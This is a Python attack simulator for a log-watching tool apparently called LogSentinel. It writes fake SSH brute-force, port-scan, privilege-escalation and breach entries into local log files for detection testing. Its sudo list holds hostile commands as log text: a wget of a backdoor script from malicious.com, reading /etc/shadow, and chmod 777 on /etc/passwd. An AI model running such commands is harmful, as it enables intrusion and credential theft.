"""
Real-time attack simulator — continuously writes attack scenarios
to log files so the watcher picks them up live.

Run in a separate terminal: python simulator.py
"""
import random
import time
import os
from datetime import datetime

# ── Config ────────────────────────────────────────────────────
INTERVAL_MIN = 2    # minimum seconds between events
INTERVAL_MAX = 6    # maximum seconds between events
LOG_DIR      = "sample_logs"

# ── Attack data ───────────────────────────────────────────────
ATTACKER_IPS = [
    "185.220.101.45", "45.33.32.156", "103.21.244.10",
    "194.165.16.72",  "91.109.190.5", "198.51.100.23",
    "203.0.113.99",   "89.248.167.131"
]
LEGIT_IPS = [
    "192.168.1.10", "192.168.1.20", "10.0.0.50", "172.16.0.5"
]
USERS     = ["root", "admin", "ubuntu", "pi", "deploy", "git", "test"]
LEGIT_USERS = ["alice", "bob", "charlie"]
PORTS     = [21, 22, 23, 25, 53, 80, 443, 3306, 5432,
             6379, 8080, 8443, 9200, 27017]
SUDO_CMDS = [
    "/bin/bash",
    "/usr/bin/python3 /tmp/shell.py",
    "/bin/systemctl restart nginx",
    "chmod 777 /etc/passwd",
    "/usr/bin/wget http://malicious.com/backdoor.sh",
    "/usr/bin/apt-get install netcat",
    "/bin/cat /etc/shadow",
    "visudo",
]
MONTHS = ["Jan","Feb","Mar","Apr","May","Jun",
          "Jul","Aug","Sep","Oct","Nov","Dec"]

os.makedirs(LOG_DIR, exist_ok=True)


# ── Helpers ───────────────────────────────────────────────────
def now_str():
    t = datetime.now()
    return f"{MONTHS[t.month-1]} {t.day:2d} {t.strftime('%H:%M:%S')}"

def append(filename, line):
    path = os.path.join(LOG_DIR, filename)
    with open(path, "a") as f:
        f.write(line + "\n")
    print(f"  [{filename}] {line[:90]}")


# ── Individual event writers ───────────────────────────────────
def write_failed_login(ip=None):
    ip   = ip or random.choice(ATTACKER_IPS)
    user = random.choice(USERS)
    port = random.randint(40000, 60000)
    pid  = random.randint(1000, 9999)
    append("auth.log",
        f"{now_str()} server sshd[{pid}]: Failed password for invalid user "
        f"{user} from {ip} port {port} ssh2")


def write_success_login(ip=None, user=None):
    ip   = ip   or random.choice(LEGIT_IPS + ATTACKER_IPS[:2])
    user = user or random.choice(LEGIT_USERS)
    port = random.randint(40000, 60000)
    pid  = random.randint(1000, 9999)
    append("auth.log",
        f"{now_str()} server sshd[{pid}]: Accepted password for {user} "
        f"from {ip} port {port} ssh2")


def write_sudo(user=None, cmd=None):
    user = user or random.choice(LEGIT_USERS)
    cmd  = cmd  or random.choice(SUDO_CMDS)
    append("auth.log",
        f"{now_str()} server sudo: {user} : TTY=pts/0 ; "
        f"PWD=/home/{user} ; USER=root ; COMMAND={cmd}")


def write_fw_block(ip=None, port=None):
    ip   = ip   or random.choice(ATTACKER_IPS)
    port = port or random.choice(PORTS)
    pid  = random.randint(1000, 9999)
    append("firewall.log",
        f"{now_str()} server kernel: [UFW BLOCK] IN=eth0 OUT= "
        f"MAC=aa:bb:cc:dd:ee:ff SRC={ip} DST=10.0.0.1 "
        f"LEN=44 TOS=0x00 PREC=0x00 TTL=64 ID={pid} DF PROTO=TCP "
        f"SPT={random.randint(40000,60000)} DPT={port} WINDOW=64240")


def write_oom(proc=None):
    proc = proc or random.choice(["python3", "java", "node", "mysql"])
    pid  = random.randint(1000, 9999)
    append("syslog.log",
        f"{now_str()} server kernel: Out of memory: Kill process "
        f"{pid} ({proc}) score 900 or sacrifice child")


def write_segfault(proc=None):
    proc = proc or random.choice(["apache2", "mysqld", "sshd"])
    pid  = random.randint(1000, 9999)
    append("syslog.log",
        f"{now_str()} server kernel: {proc}[{pid}]: segfault at 0 "
        f"ip 00007f error 4 in libc.so")


# ── Attack scenarios (sequences of events) ────────────────────
def scenario_brute_force():
    """One IP hammers SSH with many rapid failures."""
    ip    = random.choice(ATTACKER_IPS)
    burst = random.randint(8, 20)
    print(f"\n[SCENARIO] Brute force from {ip} ({burst} attempts)")
    for _ in range(burst):
        write_failed_login(ip=ip)
        time.sleep(random.uniform(0.3, 0.8))


def scenario_successful_breach():
    """Brute force followed by a successful login — worst case."""
    ip = random.choice(ATTACKER_IPS)
    print(f"\n[SCENARIO] Breach: brute force then success from {ip}")
    for _ in range(random.randint(5, 10)):
        write_failed_login(ip=ip)
        time.sleep(0.4)
    write_success_login(ip=ip, user=random.choice(USERS))
    time.sleep(1)
    write_sudo(cmd="/bin/bash")                         # get shell
    time.sleep(0.5)
    write_sudo(cmd="/bin/cat /etc/shadow")              # steal passwords
    time.sleep(0.5)
    write_sudo(cmd="/usr/bin/wget http://malicious.com/backdoor.sh")


def scenario_port_scan():
    """One IP hits many ports quickly."""
    ip     = random.choice(ATTACKER_IPS)
    ports  = random.sample(PORTS + list(range(1, 1024, 50)), 15)
    print(f"\n[SCENARIO] Port scan from {ip} ({len(ports)} ports)")
    for port in ports:
        write_fw_block(ip=ip, port=port)
        time.sleep(random.uniform(0.2, 0.5))


def scenario_priv_esc():
    """Legit user runs suspicious sudo commands."""
    user = random.choice(LEGIT_USERS)
    print(f"\n[SCENARIO] Privilege escalation by {user}")
    write_success_login(user=user, ip=random.choice(LEGIT_IPS))
    time.sleep(0.5)
    write_sudo(user=user, cmd="/bin/bash")
    time.sleep(0.3)
    write_sudo(user=user, cmd="chmod 777 /etc/passwd")
    time.sleep(0.3)
    write_sudo(user=user, cmd="/bin/cat /etc/shadow")


def scenario_system_stress():
    """Spike of OOM and segfault events."""
    print(f"\n[SCENARIO] System stress / crash events")
    for _ in range(random.randint(3, 5)):
        write_oom()
        time.sleep(0.3)
    for _ in range(random.randint(2, 3)):
        write_segfault()
        time.sleep(0.3)


def scenario_background_noise():
    """Normal-looking random events — keeps the timeline active."""
    choice = random.random()
    if choice < 0.4:
        write_failed_login()
    elif choice < 0.6:
        write_fw_block()
    elif choice < 0.8:
        write_success_login()
    else:
        write_sudo()


# ── Scenario weights (higher = more frequent) ─────────────────
SCENARIOS = [
    (scenario_brute_force,      20),
    (scenario_port_scan,        15),
    (scenario_priv_esc,         15),
    (scenario_successful_breach, 10),
    (scenario_system_stress,    10),
    (scenario_background_noise, 30),
]

# Build weighted list
WEIGHTED = []
for fn, weight in SCENARIOS:
    WEIGHTED.extend([fn] * weight)


# ── Main loop ─────────────────────────────────────────────────
def run():
    print("=" * 55)
    print("  LogSentinel — Real-time Attack Simulator")
    print("=" * 55)
    print(f"  Writing to: {LOG_DIR}/")
    print(f"  Interval:   {INTERVAL_MIN}–{INTERVAL_MAX}s between scenarios")
    print(f"  Stop with:  Ctrl+C")
    print("=" * 55 + "\n")

    scenario_count = 0
    try:
        while True:
            scenario = random.choice(WEIGHTED)
            scenario()
            scenario_count += 1
            print(f"\n  [{scenario_count} scenarios run] "
                  f"Sleeping {INTERVAL_MIN}–{INTERVAL_MAX}s...\n")
            time.sleep(random.uniform(INTERVAL_MIN, INTERVAL_MAX))

    except KeyboardInterrupt:
        print(f"\n[+] Simulator stopped after {scenario_count} scenarios.")


if __name__ == "__main__":
    run()